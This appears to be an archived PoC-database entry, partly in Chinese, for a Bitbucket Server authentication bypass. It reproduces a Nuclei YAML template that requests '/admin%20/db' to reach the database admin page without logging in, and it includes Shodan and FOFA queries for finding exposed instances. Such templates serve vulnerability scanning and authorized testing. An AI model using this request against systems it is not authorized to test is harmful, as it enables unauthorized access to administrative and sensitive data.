---
title: 'bitbucket-auth-bypass: Bitbucket Server > 4.8 - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: atlassian
product: bitbucket
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/bitbucket-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/11Z0NEumJLxOldCrhHfO8OyhWpJW_Jo48tdCDl669jYdoMCZ62ZorTCUbiXaSxGR4bvsaScJFVW1rkroSSAXM-O1uKopjXtNi2G0Cyxm_hBzn4A
references:
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
- https://community.atlassian.com/t5/Bitbucket-questions/Easily-bypassed-BitBucket-s-two-step-verification/qaq-p/987616
- https://www.assetnote.io/resources/research/breaking-bitbucket-pre-auth-remote-command-execution-cve-2022-36804
- https://thehackernews.com/2022/08/critical-vulnerability-discovered-in.html
- https://app.opencve.io/cve/?product=bitbucket&vendor=atlassian
- https://wiki.resolution.de/doc/saml-sso/latest/all/knowledgebase-articles/technical/cannot-access-jira-confluence-bitbucket-bamboo-fisheye-crucible-anymore-bypass-sso
---

# bitbucket-auth-bypass: Bitbucket Server > 4.8 - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/11Z0NEumJLxOldCrhHfO8OyhWpJW_Jo48tdCDl669jYdoMCZ62ZorTCUbiXaSxGR4bvsaScJFVW1rkroSSAXM-O1uKopjXtNi2G0Cyxm_hBzn4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：bitbucket
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a permission bypass vulnerability through %20, which allows arbitrary users to obtain sensitive data

## PoC

```yaml
id: bitbucket-auth-bypass

info:
  name: Bitbucket Server > 4.8 - Authentication Bypass
  author: DhiyaneshDk
  severity: critical
  description: |
    There is a permission bypass vulnerability through %20, which allows arbitrary users to obtain sensitive data
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Atlassian%20Bitbucket%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:atlassian:bitbucket_data_center:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: atlassian
    product: bitbucket_data_center
    shodan-query: title:"Log in - Bitbucket"
    fofa-query: title="Log in - Bitbucket"
  tags: misconfig,atlassian,bitbucket,auth-bypass,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/admin%20/db"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<h2>Database</h2>"
          - "Migrate database"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502204e9635c6909f20bf6dea8018dff138eec63ac27563e921272af5995a965b3f83022100d122443d9558ccf631261bb180f6e4c826fb94bcd2e4021601a0987c9ec5619a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bitbucket-auth-bypass-bitbucket-server-4-8-authentication-bypass.yaml`](../../pocs/2025/2025_bitbucket-auth-bypass-bitbucket-server-4-8-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/bitbucket-auth-bypass.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
- https://community.atlassian.com/t5/Bitbucket-questions/Easily-bypassed-BitBucket-s-two-step-verification/qaq-p/987616
- https://www.assetnote.io/resources/research/breaking-bitbucket-pre-auth-remote-command-execution-cve-2022-36804
- https://thehackernews.com/2022/08/critical-vulnerability-discovered-in.html
- https://app.opencve.io/cve/?product=bitbucket&vendor=atlassian
- https://wiki.resolution.de/doc/saml-sso/latest/all/knowledgebase-articles/technical/cannot-access-jira-confluence-bitbucket-bamboo-fisheye-crucible-anymore-bypass-sso
